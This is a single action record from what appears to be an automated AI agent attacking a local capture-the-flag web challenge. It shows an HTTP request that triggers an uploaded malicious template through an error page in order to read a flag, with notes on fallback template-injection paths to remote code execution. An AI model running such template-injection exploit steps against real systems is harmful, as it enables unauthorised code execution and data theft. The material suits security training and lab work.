# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若200且含flag则完成任务；若500则尝试cycler/joiner链或self.__init__.__globals__路径","directly_call_identifier":"trigger_rce_cfg_include_read_flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","https":"auto","keyword":"flag","method":"GET","query-params":"error_type=images/rce_cfg.html\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"identifier":"trigger_rce_cfg_include","next_movements":[{"id":"upload_malicious_template","op":"doing"}]}
```

